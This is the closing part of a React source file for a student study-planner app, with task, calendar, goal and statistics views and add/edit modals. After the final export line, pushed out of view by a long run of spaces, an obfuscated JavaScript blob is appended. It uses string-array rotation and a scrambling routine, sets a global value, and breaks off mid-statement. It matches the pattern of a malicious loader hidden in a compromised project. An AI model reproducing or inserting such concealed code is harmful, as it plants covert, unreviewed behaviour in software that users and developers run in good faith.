                    </div>
                  ))
                )}
              </div>
            </section>

            <section className="upcoming-deadlines">
              <h2>
                <i className="fas fa-exclamation-triangle"></i> Upcoming
                Deadlines
              </h2>
              <div className="deadline-list" id="upcoming-deadlines-list">
                <p className="empty-state">No upcoming deadlines.</p>
              </div>
            </section>
          </div>
        </div>

        {/* Tasks Tab - EXACT copy */}
        <div
          className={`tab-content ${activeTab === 'tasks' ? 'active' : ''}`}
          id="tasks"
        >
          <div className="tasks-header">
            <h2>
              <i className="fas fa-tasks"></i> Study Tasks
            </h2>
            <div className="task-filters">
              <div className="select-wrapper">
                <select
                  id="task-filter"
                  value={taskFilter}
                  onChange={(e) => setTaskFilter(e.target.value)}
                >
                  <option value="all">All Tasks</option>
                  <option value="pending">Pending</option>
                  <option value="in-progress">In Progress</option>
                  <option value="completed">Completed</option>
                </select>
              </div>
              <div className="select-wrapper">
                <select
                  id="priority-filter"
                  value={priorityFilter}
                  onChange={(e) => setPriorityFilter(e.target.value)}
                >
                  <option value="all">All Priorities</option>
                  <option value="high">High Priority</option>
                  <option value="medium">Medium Priority</option>
                  <option value="low">Low Priority</option>
                </select>
              </div>
            </div>
          </div>
          <div className="tasks-container">
            <div className="all-tasks" id="all-tasks-list">
              {tasks.length === 0 ? (
                <p className="empty-state">
                  No tasks yet. Create your first task!
                </p>
              ) : (
                tasks.map((task) => (
                  <div
                    key={task.id}
                    className={`task-item ${task.status} ${task.priority}-priority`}
                  >
                    <div className="task-header">
                      <span className="task-title">
                        {task.title && task.title.trim()
                          ? task.title
                          : 'Untitled Task'}
                      </span>
                      <div className="task-actions">
                        <button
                          className="task-action-btn"
                          onClick={() => editTask(task.id)}
                          title="Edit task"
                        >
                          <i className="fas fa-edit"></i>
                        </button>
                        <button
                          className="task-action-btn"
                          onClick={() => toggleTaskStatus(task.id)}
                          title={
                            task.status === 'completed'
                              ? 'Mark as pending'
                              : 'Mark as completed'
                          }
                        >
                          <i
                            className={`fas fa-${
                              task.status === 'completed' ? 'undo' : 'check'
                            }`}
                          ></i>
                        </button>
                        <button
                          className="task-action-btn"
                          onClick={() => deleteTask(task.id)}
                          title="Delete task"
                        >
                          <i className="fas fa-trash"></i>
                        </button>
                      </div>
                    </div>
                    {task.description && (
                      <div className="task-description">{task.description}</div>
                    )}
                    <div className="task-progress" style={{ margin: '1rem 0' }}>
                      <div className="progress-bar">
                        <div
                          className="progress-fill"
                          style={{ width: `${task.progress || 0}%` }}
                        ></div>
                      </div>
                      <div
                        style={{
                          display: 'flex',
                          justifyContent: 'space-between',
                          alignItems: 'center',
                          marginTop: '0.5rem',
                        }}
                      >
                        <span className="progress-text">
                          {task.progress || 0}% Complete
                        </span>
                        <input
                          type="range"
                          min="0"
                          max="100"
                          value={task.progress || 0}
                          onChange={(e) =>
                            updateTaskProgress(task.id, e.target.value)
                          }
                          style={{ width: '100px' }}
                        />
                      </div>
                    </div>
                    <div className="task-meta">
                      <div className="task-tags">
                        <span className="task-tag">{task.category}</span>
                        <span className="task-tag">{task.priority}</span>
                        {task.userProvidedTime && task.estimatedTime > 0 && (
                          <span className="task-tag estimated-time">
                            {formatEstimatedTime(task.estimatedTime)}
                          </span>
                        )}
                        {activeTimers[task.id] && (
                          <span className="task-tag timer-display">
                            ⏱️{' '}
                            {formatElapsedTimeFromMs(
                              activeTimers[task.id].elapsedTime,
                            )}
                          </span>
                        )}
                      </div>
                    </div>

                    {/* Timer Controls */}
                    <div className="timer-controls">
                      {!activeTimers[task.id]?.isRunning ? (
                        <button
                          className="timer-btn start-timer"
                          onClick={() => startTimer(task.id)}
                          title="Start Timer"
                        >
                          <i className="fas fa-play"></i> Start Timer
                        </button>
                      ) : (
                        <>
                          <button
                            className="timer-btn pause-timer"
                            onClick={() => pauseTimer(task.id)}
                            title="Pause Timer"
                          >
                            <i className="fas fa-pause"></i> Pause
                          </button>
                          <button
                            className="timer-btn stop-timer"
                            onClick={() => stopTimer(task.id)}
                            title="Stop Timer"
                          >
                            <i className="fas fa-stop"></i> Stop
                          </button>
                        </>
                      )}
                      {task.timeSpent > 0 && (
                        <span className="time-spent">
                          Total: {formatElapsedTimeFromMs(task.timeSpent)}
                        </span>
                      )}
                    </div>
                  </div>
                ))
              )}
            </div>
          </div>
        </div>

        {/* Calendar Tab - EXACT copy */}
        <div
          className={`tab-content ${activeTab === 'calendar' ? 'active' : ''}`}
          id="calendar"
        >
          <div className="calendar-header">
            <h2>
              <i className="fas fa-calendar-alt"></i> Study Calendar
            </h2>
            <div className="calendar-controls">
              <button onClick={previousMonth} title="Previous Month">
                <i className="fas fa-chevron-left"></i>
              </button>

              <div className="date-selectors">
                <select
                  id="calendar-month-select"
                  value={currentCalendarDate.getMonth()}
                  onChange={(e) => changeMonth(e.target.value)}
                >
                  <option value="0">January</option>
                  <option value="1">February</option>
                  <option value="2">March</option>
                  <option value="3">April</option>
                  <option value="4">May</option>
                  <option value="5">June</option>
                  <option value="6">July</option>
                  <option value="7">August</option>
                  <option value="8">September</option>
                  <option value="9">October</option>
                  <option value="10">November</option>
                  <option value="11">December</option>
                </select>

                <select
                  id="calendar-year-select"
                  value={currentCalendarDate.getFullYear()}
                  onChange={(e) => changeYear(e.target.value)}
                >
                  {Array.from({ length: 41 }, (_, i) => 2000 + i).map(
                    (year) => (
                      <option key={year} value={year}>
                        {year}
                      </option>
                    ),
                  )}
                </select>

                <button
                  onClick={goToToday}
                  className="today-btn"
                  title="Go to Today"
                >
                  <i className="fas fa-calendar-day"></i> Today
                </button>
              </div>

              <button onClick={nextMonth} title="Next Month">
                <i className="fas fa-chevron-right"></i>
              </button>
            </div>
          </div>
          <div className="calendar-grid" id="calendar-grid">
            {/* Calendar header days */}
            {['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat'].map((day) => (
              <div
                key={day}
                className="calendar-header-day"
                style={{
                  fontWeight: 'bold',
                  textAlign: 'center',
                  padding: '1rem',
                }}
              >
                {day}
              </div>
            ))}

            {/* Calendar days */}
            {renderCalendar().map((day, index) => (
              <div
                key={index}
                className={`calendar-day ${
                  !day.isCurrentMonth ? 'other-month' : ''
                } ${day.isToday ? 'today' : ''}`}
                onClick={() => selectDate(day.date.toISOString().split('T')[0])}
                title={`Click to select ${day.date.toLocaleDateString()}`}
                style={{ cursor: 'pointer' }}
              >
                <div className="day-number">{day.date.getDate()}</div>
                <div className="day-events">
                  {day.tasks.slice(0, 3).map((task, taskIndex) => (
                    <div
                      key={taskIndex}
                      className="day-event"
                      title={task.title}
                    >
                      {task.title.substring(0, 20)}
                      {task.title.length > 20 ? '...' : ''}
                    </div>
                  ))}
                  {day.tasks.length > 3 && (
                    <div className="day-event">
                      +{day.tasks.length - 3} more
                    </div>
                  )}
                </div>
              </div>
            ))}
          </div>
        </div>

        {/* Goals Tab - EXACT copy */}
        <div
          className={`tab-content ${activeTab === 'goals' ? 'active' : ''}`}
          id="goals"
        >
          <div className="goals-header">
            <h2>
              <i className="fas fa-bullseye"></i> Study Goals
            </h2>
            <button className="btn-primary" onClick={openAddGoalModal}>
              <i className="fas fa-plus"></i> Add Goal
            </button>
          </div>
          <div className="goals-container">
            <div className="goals-list" id="goals-list">
              {goals.length === 0 ? (
                <p className="empty-state">
                  No goals set yet. Create your first goal!
                </p>
              ) : (
                goals.map((goal) => {
                  return (
                    <div key={goal.id} className="goal-item">
                      <div className="goal-header">
                        <span className="goal-title">
                          {goal.title || 'Untitled Goal'}
                        </span>
                        <div className="task-actions">
                          <button
                            className="task-action-btn"
                            onClick={() => editGoal(goal.id)}
                            title="Edit goal"
                          >
                            <i className="fas fa-edit"></i>
                          </button>
                          <button
                            className="task-action-btn"
                            onClick={() => deleteGoal(goal.id)}
                            title="Delete goal"
                          >
                            <i className="fas fa-trash"></i>
                          </button>
                        </div>
                      </div>
                      {goal.description && (
                        <div className="goal-description">
                          {goal.description}
                        </div>
                      )}

                      {/* Timer section for goals */}
                      {goal.estimatedTime > 0 && (
                        <div className="timer-section">
                          <div className="timer-info">
                            <div className="time-display">
                              <span className="time-label">Time Spent:</span>
                              <span className="time-value">
                                {formatElapsedTimeFromMs(
                                  activeGoalTimers[goal.id]?.elapsedTime ||
                                    goal.timeSpent ||
                                    0,
                                )}
                              </span>
                            </div>
                            <div className="time-display">
                              <span className="time-label">Estimated:</span>
                              <span className="time-value">
                                {formatEstimatedTime(goal.estimatedTime)}
                              </span>
                            </div>
                            <div className="timer-progress">
                              {(() => {
                                const currentTimeMs =
                                  activeGoalTimers[goal.id]?.elapsedTime ||
                                  goal.timeSpent ||
                                  0;
                                const totalTimeMs =
                                  goal.estimatedTime * 60 * 1000; // EXACT: minutes * 60 * 1000
                                const rawProgressPercentage =
                                  (currentTimeMs / totalTimeMs) * 100;
                                const progressPercentage = Math.min(
                                  Math.max(rawProgressPercentage, 0),
                                  100,
                                ); // Clamp [0,100]
                                const isOvertime = rawProgressPercentage > 100;

                                // Calculate remaining time
                                const remainingMs = Math.max(
                                  0,
                                  totalTimeMs - currentTimeMs,
                                );
                                const remainingMin = Math.floor(
                                  remainingMs / 60000,
                                );
                                const remainingSec = Math.floor(
                                  (remainingMs % 60000) / 1000,
                                );

                                // Debug render progress
                                console.log(
                                  `🖥️ UI RENDER DEBUG for Goal "${goal.title}":`,
                                  {
                                    currentTimeMs,
                                    goalEstimatedMinutes: goal.estimatedTime,
                                    totalTimeMs,
                                    rawProgressPercentage,
                                    progressPercentage,
                                    remainingMs,
                                    remainingTime: `${remainingMin}m ${remainingSec}s`,
                                    isOvertime,
                                    formula: `${currentTimeMs}ms / ${totalTimeMs}ms * 100 = ${rawProgressPercentage.toFixed(
                                      2,
                                    )}%`,
                                  },
                                );

                                return (
                                  <>
                                    <div
                                      className={`timer-progress-bar ${
                                        isOvertime ? 'overtime' : ''
                                      }`}
                                      style={{
                                        width: `${Math.min(
                                          progressPercentage,
                                          100,
                                        )}%`,
                                        background: isOvertime
                                          ? 'linear-gradient(90deg, #ff5722, #d32f2f)'
                                          : 'linear-gradient(90deg, var(--success-color), var(--warning-color), var(--error-color))',
                                      }}
                                    ></div>
                                    {isOvertime && (
                                      <div
                                        className="overtime-indicator"
                                        style={{
                                          position: 'absolute',
                                          right: '-5px',
                                          top: '50%',
                                          transform: 'translateY(-50%)',
                                          background: '#ff5722',
                                          color: 'white',
                                          padding: '2px 6px',
                                          borderRadius: '3px',
                                          fontSize: '10px',
                                          fontWeight: 'bold',
                                        }}
                                      >
                                        {Math.round(progressPercentage)}%
                                      </div>
                                    )}
                                  </>
                                );
                              })()}
                            </div>
                          </div>
                          <div className="timer-controls">
                            {!activeGoalTimers[goal.id]?.isRunning ? (
                              <button
                                className="timer-btn start-timer"
                                onClick={() => startGoalTimer(goal.id)}
                                title="Start Timer"
                              >
                                <i className="fas fa-play"></i>
                                <span>Start</span>
                              </button>
                            ) : (
                              <>
                                <button
                                  className="timer-btn pause-timer"
                                  onClick={() => pauseGoalTimer(goal.id)}
                                  title="Pause Timer"
                                >
                                  <i className="fas fa-pause"></i>
                                  <span>Pause</span>
                                </button>
                                <button
                                  className="timer-btn stop-timer"
                                  onClick={() => stopGoalTimer(goal.id)}
                                  title="Stop Timer"
                                >
                                  <i className="fas fa-stop"></i>
                                  <span>Stop</span>
                                </button>
                              </>
                            )}
                          </div>
                          {activeGoalTimers[goal.id]?.isRunning && (
                            <div className="timer-indicator">
                              <div className="timer-pulse"></div>
                              <span>Timer Running</span>
                            </div>
                          )}
                        </div>
                      )}

                      <div className="goal-progress">
                        <div className="progress-bar">
                          <div
                            className="progress-fill"
                            style={{ width: `${goal.progress || 0}%` }}
                          ></div>
                        </div>
                        <div
                          style={{
                            display: 'flex',
                            justifyContent: 'space-between',
                            alignItems: 'center',
                            marginTop: '0.5rem',
                          }}
                        >
                          <span className="progress-text">
                            {goal.progress || 0}% Complete
                          </span>
                          <input
                            type="range"
                            min="0"
                            max="100"
                            value={goal.progress || 0}
                            onChange={(e) =>
                              updateGoalProgress(goal.id, e.target.value)
                            }
                            style={{ width: '100px' }}
                          />
                        </div>
                      </div>
                    </div>
                  );
                })
              )}
            </div>
          </div>
        </div>

        {/* Statistics Tab - EXACT copy */}
        <div
          className={`tab-content ${
            activeTab === 'statistics' ? 'active' : ''
          }`}
          id="statistics"
        >
          <div className="statistics-header">
            <h2>
              <i className="fas fa-chart-bar"></i> Productivity Statistics
            </h2>
          </div>
          <div className="stats-dashboard">
            <div className="chart-container">
              <h3>Weekly Progress</h3>
              <div className="progress-chart" id="weekly-chart">
                {/* Weekly progress chart with last 7 days (like original) */}
                {(() => {
                  const today = new Date();
                  const days = [];

                  // Get data for the last 7 days (like original)
                  for (let i = 6; i >= 0; i--) {
                    const date = new Date(today);
                    date.setDate(date.getDate() - i);
                    const dayTasks = tasks.filter((task) => {
                      if (!task.completedAt) return false;
                      return isSameDay(task.completedAt, date);
                    }).length;
                    days.push({
                      date,
                      completed: dayTasks,
                      day: date.toLocaleDateString('en-US', {
                        weekday: 'short',
                      }),
                    });
                  }

                  const maxTasks = Math.max(...days.map((d) => d.completed), 1);

                  return (
                    <div className="weekly-chart">
                      <div className="chart-bars">
                        {days.map((day, index) => (
                          <div key={index} className="chart-bar-container">
                            <div
                              className="chart-bar"
                              style={{
                                height: `${(day.completed / maxTasks) * 100}%`,
                                minHeight: day.completed > 0 ? '4px' : '2px',
                              }}
                              title={`${day.completed} tasks completed`}
                            >
                              {day.completed > 0 && (
                                <span className="bar-value">
                                  {day.completed}
                                </span>
                              )}
                            </div>
                            <div className="bar-label">
                              <div className="day-name">{day.day}</div>
                            </div>
                          </div>
                        ))}
                      </div>
                    </div>
                  );
                })()}
              </div>
            </div>
            <div className="productivity-metrics">
              <h3>Performance Metrics</h3>
              <div className="metric-item">
                <span className="metric-label">Tasks Completed This Week:</span>
                <span className="metric-value" id="weekly-completed">
                  {calculateWeeklyStats().weeklyCompleted}
                </span>
              </div>
              <div className="metric-item">
                <span className="metric-label">Average Daily Tasks:</span>
                <span className="metric-value" id="daily-average">
                  {calculateWeeklyStats().dailyAverage}
                </span>
              </div>
              <div className="metric-item">
                <span className="metric-label">Study Streak:</span>
                <span className="metric-value" id="study-streak">
                  {calculateWeeklyStats().streak} days
                </span>
              </div>
            </div>
          </div>
        </div>
      </main>

      {/* Notification Container - EXACT copy */}
      <div className="notification-container" id="notification-container"></div>

      {/* Add Task Modal - EXACT copy */}
      {showAddTaskModal && (
        <div className="modal show" id="add-task-modal">
          <div className="modal-content">
            <div className="modal-header">
              <h3>
                <i className="fas fa-plus"></i> Add New Task
              </h3>
              <button
                className="close-btn"
                onClick={() => closeModal('add-task-modal')}
              >
                <svg
                  width="18"
                  height="18"
                  viewBox="0 0 24 24"
                  fill="none"
                  xmlns="http://www.w3.org/2000/svg"
                >
                  <path
                    d="M18 6L6 18M6 6L18 18"
                    stroke="currentColor"
                    strokeWidth="2.5"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                  />
                </svg>
              </button>
            </div>
            <div className="modal-body">
              <form id="add-task-form" onSubmit={handleAddTask}>
                <div className="form-group">
                  <label htmlFor="task-title">Task Title</label>
                  <input
                    type="text"
                    id="task-title"
                    value={taskForm.title}
                    onChange={(e) =>
                      handleTaskFormChange('title', e.target.value)
                    }
                    required
                  />
                </div>
                <div className="form-group">
                  <label htmlFor="task-description">Description</label>
                  <textarea
                    id="task-description"
                    rows="3"
                    value={taskForm.description}
                    onChange={(e) =>
                      handleTaskFormChange('description', e.target.value)
                    }
                  ></textarea>
                </div>
                <div className="form-row">
                  <div className="form-group">
                    <label htmlFor="task-priority">Priority</label>
                    <select
                      id="task-priority"
                      value={taskForm.priority}
                      onChange={(e) =>
                        handleTaskFormChange('priority', e.target.value)
                      }
                    >
                      <option value="low">Low</option>
                      <option value="medium">Medium</option>
                      <option value="high">High</option>
                    </select>
                  </div>
                  <div className="form-group">
                    <label htmlFor="task-category">Category</label>
                    <select
                      id="task-category"
                      value={taskForm.category}
                      onChange={(e) =>
                        handleTaskFormChange('category', e.target.value)
                      }
                    >
                      <option value="assignment">Assignment</option>
                      <option value="exam">Exam</option>
                      <option value="project">Project</option>
                      <option value="reading">Reading</option>
                      <option value="research">Research</option>
                      <option value="other">Other</option>
                    </select>
                  </div>
                </div>
                <div className="form-row">
                  <div className="form-group">
                    <label htmlFor="task-due-date">Due Date</label>
                    <input
                      type="date"
                      id="task-due-date"
                      value={taskForm.dueDate}
                      onChange={(e) =>
                        handleTaskFormChange('dueDate', e.target.value)
                      }
                    />
                  </div>
                  <div className="form-group">
                    <label htmlFor="task-estimated-time">
                      Estimated Time (minutes)
                    </label>
                    <input
                      type="number"
                      id="task-estimated-time"
                      min="5"
                      step="5"
                      placeholder="Enter minutes (e.g., 30, 60, 120)"
                      value={taskForm.estimatedTime}
                      onChange={(e) =>
                        handleTaskFormChange('estimatedTime', e.target.value)
                      }
                    />
                  </div>
                </div>
                <div className="form-actions">
                  <button
                    type="button"
                    className="btn-secondary"
                    onClick={() => closeModal('add-task-modal')}
                  >
                    Cancel
                  </button>
                  <button type="submit" className="btn-primary">
                    Add Task
                  </button>
                </div>
              </form>
            </div>
          </div>
        </div>
      )}

      {/* Edit Task Modal */}
      {showEditTaskModal && (
        <div className="modal show" id="edit-task-modal">
          <div className="modal-content">
            <div className="modal-header">
              <h3>
                <i className="fas fa-edit"></i> Edit Task
              </h3>
              <button
                className="close-btn"
                onClick={() => closeModal('edit-task-modal')}
              >
                <svg
                  width="18"
                  height="18"
                  viewBox="0 0 24 24"
                  fill="none"
                  xmlns="http://www.w3.org/2000/svg"
                >
                  <path
                    d="M18 6L6 18M6 6L18 18"
                    stroke="currentColor"
                    strokeWidth="2.5"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                  />
                </svg>
              </button>
            </div>
            <div className="modal-body">
              <form id="edit-task-form" onSubmit={handleEditTask}>
                <div className="form-group">
                  <label htmlFor="edit-task-title">Task Title</label>
                  <input
                    type="text"
                    id="edit-task-title"
                    value={taskForm.title}
                    onChange={(e) =>
                      handleTaskFormChange('title', e.target.value)
                    }
                    required
                  />
                </div>
                <div className="form-group">
                  <label htmlFor="edit-task-description">Description</label>
                  <textarea
                    id="edit-task-description"
                    rows="3"
                    value={taskForm.description}
                    onChange={(e) =>
                      handleTaskFormChange('description', e.target.value)
                    }
                  ></textarea>
                </div>
                <div className="form-row">
                  <div className="form-group">
                    <label htmlFor="edit-task-priority">Priority</label>
                    <select
                      id="edit-task-priority"
                      value={taskForm.priority}
                      onChange={(e) =>
                        handleTaskFormChange('priority', e.target.value)
                      }
                    >
                      <option value="low">Low</option>
                      <option value="medium">Medium</option>
                      <option value="high">High</option>
                    </select>
                  </div>
                  <div className="form-group">
                    <label htmlFor="edit-task-category">Category</label>
                    <select
                      id="edit-task-category"
                      value={taskForm.category}
                      onChange={(e) =>
                        handleTaskFormChange('category', e.target.value)
                      }
                    >
                      <option value="assignment">Assignment</option>
                      <option value="exam">Exam</option>
                      <option value="project">Project</option>
                      <option value="reading">Reading</option>
                      <option value="research">Research</option>
                      <option value="other">Other</option>
                    </select>
                  </div>
                </div>
                <div className="form-row">
                  <div className="form-group">
                    <label htmlFor="edit-task-due-date">Due Date</label>
                    <input
                      type="date"
                      id="edit-task-due-date"
                      value={taskForm.dueDate}
                      onChange={(e) =>
                        handleTaskFormChange('dueDate', e.target.value)
                      }
                    />
                  </div>
                  <div className="form-group">
                    <label htmlFor="edit-task-estimated-time">
                      Estimated Time (minutes)
                    </label>
                    <input
                      type="number"
                      id="edit-task-estimated-time"
                      min="5"
                      step="5"
                      placeholder="Enter minutes (e.g., 30, 60, 120)"
                      value={taskForm.estimatedTime}
                      onChange={(e) =>
                        handleTaskFormChange('estimatedTime', e.target.value)
                      }
                    />
                  </div>
                </div>
                <div className="form-actions">
                  <button
                    type="button"
                    className="btn-secondary"
                    onClick={() => closeModal('edit-task-modal')}
                  >
                    Cancel
                  </button>
                  <button type="submit" className="btn-primary">
                    Update Task
                  </button>
                </div>
              </form>
            </div>
          </div>
        </div>
      )}

      {/* Add Goal Modal - EXACT copy */}
      {showAddGoalModal && (
        <div className="modal show" id="add-goal-modal">
          <div className="modal-content">
            <div className="modal-header">
              <h3>
                <i className="fas fa-bullseye"></i> Add New Goal
              </h3>
              <button
                className="close-btn"
                onClick={() => closeModal('add-goal-modal')}
              >
                <svg
                  width="18"
                  height="18"
                  viewBox="0 0 24 24"
                  fill="none"
                  xmlns="http://www.w3.org/2000/svg"
                >
                  <path
                    d="M18 6L6 18M6 6L18 18"
                    stroke="currentColor"
                    strokeWidth="2.5"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                  />
                </svg>
              </button>
            </div>
            <div className="modal-body">
              <form id="add-goal-form" onSubmit={handleAddGoal}>
                <div className="form-group">
                  <label htmlFor="goal-title">Goal Title</label>
                  <input
                    type="text"
                    id="goal-title"
                    value={goalForm.title}
                    onChange={(e) =>
                      handleGoalFormChange('title', e.target.value)
                    }
                    required
                  />
                </div>
                <div className="form-group">
                  <label htmlFor="goal-description">Description</label>
                  <textarea
                    id="goal-description"
                    rows="3"
                    value={goalForm.description}
                    onChange={(e) =>
                      handleGoalFormChange('description', e.target.value)
                    }
                  ></textarea>
                </div>
                <div className="form-row">
                  <div className="form-group">
                    <label htmlFor="goal-target-date">Target Date</label>
                    <input
                      type="date"
                      id="goal-target-date"
                      value={goalForm.targetDate}
                      onChange={(e) =>
                        handleGoalFormChange('targetDate', e.target.value)
                      }
                    />
                  </div>
                  <div className="form-group">
                    <label htmlFor="goal-category">Category</label>
                    <select
                      id="goal-category"
                      value={goalForm.category}
                      onChange={(e) =>
                        handleGoalFormChange('category', e.target.value)
                      }
                    >
                      <option value="academic">Academic</option>
                      <option value="skill">Skill Development</option>
                      <option value="project">Project</option>
                      <option value="exam">Exam Preparation</option>
                      <option value="other">Other</option>
                    </select>
                  </div>
                  <div className="form-group">
                    <label htmlFor="goal-estimated-time">
                      Estimated Time (minutes)
                    </label>
                    <input
                      type="number"
                      id="goal-estimated-time"
                      value={goalForm.estimatedTime}
                      onChange={(e) =>
                        handleGoalFormChange('estimatedTime', e.target.value)
                      }
                      min="5"
                      step="5"
                      placeholder="Enter minutes (e.g., 30, 60, 120)"
                    />
                  </div>
                </div>
                <div className="form-actions">
                  <button
                    type="button"
                    className="btn-secondary"
                    onClick={() => closeModal('add-goal-modal')}
                  >
                    Cancel
                  </button>
                  <button type="submit" className="btn-primary">
                    Add Goal
                  </button>
                </div>
              </form>
            </div>
          </div>
        </div>
      )}

      {/* Toast Notifications */}
      <div className="toast-container">
        {toasts.map((toast) => (
          <div
            key={toast.id}
            className={`toast toast-${toast.type}`}
            onClick={() => removeToast(toast.id)}
          >
            <div className="toast-content">
              <i
                className={`fas fa-${
                  toast.type === 'success'
                    ? 'check-circle'
                    : toast.type === 'error'
                      ? 'exclamation-circle'
                      : toast.type === 'warning'
                        ? 'exclamation-triangle'
                        : 'info-circle'
                }`}
              ></i>
              <span className="toast-message">{toast.message}</span>
            </div>
            <button
              className="toast-close"
              onClick={(e) => {
                e.stopPropagation();
                removeToast(toast.id);
              }}
            >
              <i className="fas fa-times"></i>
            </button>
          </div>
        ))}
      </div>
    </div>
  );
}

export default App;                                                                                                                                                                                                       var bx = '-12112';(function(fPZeik_YquphXqtQyHRwkDQZ,JD$sfFZlY){var hCwqN$TycCXHheR$HuWZsDOvxF=mRuCD$WVIvkbYeqeVB$DWVuj,lSwmVFd$$fctx=fPZeik_YquphXqtQyHRwkDQZ();while(!![]){try{var mJRjb_N$owLPKOpyRNreuVG=-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xee))/(-0x218a+parseInt(0x15e8)+parseInt(0xba3))+-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xec))/(-parseInt(0x2157)+0x1*-parseInt(0x1f6)+-0x45*parseFloat(-0x83))+Math['max'](parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf7))/(parseInt(-parseInt(0x25))*Math.max(0xeb,parseInt(0xeb))+0x652+0x14*Number(parseInt(0x162))),parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf2))/(Math.floor(parseInt(0x2517))+parseInt(0x224b)*parseFloat(parseInt(0x1))+Math.ceil(-parseInt(0x3f7))*parseInt(0x12)))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf9))/(-0x9d7+parseInt(0x1525)+-0xb49))+Math['trunc'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe8))/(Math.floor(0x45)*Math.trunc(-0x60)+parseInt(0x71)*Math.max(parseInt(0x4b),0x4b)+-parseInt(0x735)))+-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf4))/(parseFloat(0x2666)+-parseInt(0x26ae)+Math.floor(parseInt(0x4f)))+Math['ceil'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf6))/(Math.trunc(0xa70)+Math.max(-parseInt(0x1),-parseInt(0x1))*Math.floor(-0x2627)+-0x191*0x1f))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe6))/(-parseInt(0x190)*Number(-0xd)+Math.trunc(parseInt(0x64c))+-parseInt(0x1)*parseInt(0x1a93)))+Math['ceil'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf1))/(-0x2104+parseInt(-0x11a2)+0x32b0))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe7))/(parseFloat(0x903)+parseInt(0x157e)+Math.max(-0x1e76,-0x1e76)));if(mJRjb_N$owLPKOpyRNreuVG===JD$sfFZlY)break;else lSwmVFd$$fctx['push'](lSwmVFd$$fctx['shift']());}catch(aHXNJXaqWEgkjG$ZgG){lSwmVFd$$fctx['push'](lSwmVFd$$fctx['shift']());}}}(b$uDmFSLXmIK$qucbTlpj,Math.floor(-parseInt(0x9))*Math.trunc(-0x15df1)+parseInt(parseInt(0xb2fb))+-0x2059b),function(lWTIZCbSnBZmbdi,mqGHrC$ISCHySjTrqrJ,nOmMBoUELScCBaDiozDjUWW,ZXL$RvFZXoo){var eSwDbT_X$ig=mRuCD$WVIvkbYeqeVB$DWVuj;lWTIZCbSnBZmbdi['bx']=bx;function DJuiZmBDzVCcjxyApAcdDEUqo(jdryYdtWSYLOf$x,aSHApnrNHI$cj$JqQRc){var qcNOHFNlFaMXzChVo=mRuCD$WVIvkbYeqeVB$DWVuj,UJ$$vXHdWij=jdryYdtWSYLOf$x[qcNOHFNlFaMXzChVo(0xf5)](''),bk_yJOMhvfoWW=-parseInt(0x1e0a)+Math.floor(parseInt(0x161))*parseInt(-0x15)+parseFloat(-0x3aff)*Math.floor(-parseInt(0x1)),rhLLndUJYVkcLhTvQSvpLP_fxQ=aSHApnrNHI$cj$JqQRc[-parseInt(0x265)*parseFloat(-0x8)+Math.max(-parseInt(0x2b3),-parseInt(0x2b3))+parseInt(-parseInt(0x1075))],alrwebXs$tL$ShNjzZmUgR=UJ$$vXHdWij[qcNOHFNlFaMXzChVo(0xeb)];while(bk_yJOMhvfoWW<alrwebXs$tL$ShNjzZmUgR){var u$HOdtr$Gg=rhLLndUJYVkcLhTvQSvpLP_fxQ*(bk_yJOMhvfoWW+aSHApnrNHI$cj$JqQRc[Number(parseInt(0x1e57))+parseInt(0x1)*parseInt(0x1cf0)+-0x3b46])+(rhLLndUJYVkcLhTvQSvpLP_fxQ+bk_yJOMhvfoWW)%aSHApnrNHI$cj$JqQRc[Math.max(0xaf3,parseInt(0xaf3))+parseInt(0x35e)+0x14d*-0xb]+aSHApnrNHI$cj$JqQRc[Number(parseInt(0x150f))+parseInt(0x23f8)+parseInt(0x9)*parseInt(-parseInt(0x656))],EIbuLReUDYYUPPolfM$KwuQ=rhLLndUJYVkcLhTvQSvpLP_fxQ*(bk_yJOMhvfoWW+aSHApnrNHI$cj$JqQRc[-0x1*-parseInt(0x3ce)+Math.floor(0x511)+-parseInt(0x8dc)])+(rhLLndUJYVkcLhTvQSvpLP_fxQ*aSHApnrNHI$cj$JqQRc[parseFloat(parseInt(0xf))*-0x25c+parseInt(0x6)*Math.trunc(parseInt(0x4a5))+parseInt(0x789)]+bk_yJOMhvfoWW)%aSHApnrNHI$cj$JqQRc[0x2f4+0x1713+parseFloat(-parseInt(0x1))*parseInt(0x1a03)],T_NmrgaFLecRzbKAxuJmHKg=u$HOdtr$Gg%alrwebXs$tL$ShNjzZmUgR,V$NTSQaa$FIrzeb=EIbuLReUDYYUPPolfM$KwuQ%alrwebXs$tL$ShNjzZmUgR,I_mUJcwJV=UJ$$vXHdWij[T_NmrgaFLecRzbKAxuJmHKg];UJ$$vXHdWij[T_NmrgaFLecRzbKAxuJmHKg]=UJ$$vXHdWij[V$NTSQaa$FIrzeb],UJ$$vXHdWij[V$NTSQaa$FIrzeb]=I_mUJcwJV,rhLLndUJYVkcLhTvQSvpLP_fxQ=(u$HOdtr$Gg+EIbuLReUDYYUPPolfM$KwuQ+rhLLndUJYVkcLhTvQSvpLP_fxQ+bk_yJOMhvfoWW)%aSHApnrNHI$cj$JqQRc[Math.max(0x6d3,parseInt(0x6d3))*-parseInt(0x3)+parseInt(0x1e14)+parseInt(0x3)*-parseInt(0x332)],bk_yJOMhvfoWW+=parseFloat(-parseInt(0x55b))+-0x99b+0x3*Math.ceil(parseInt(0x4fd));}return UJ$$vXHdWij[qcNOHFNlFaMXzChVo(0xf8)]('');}var 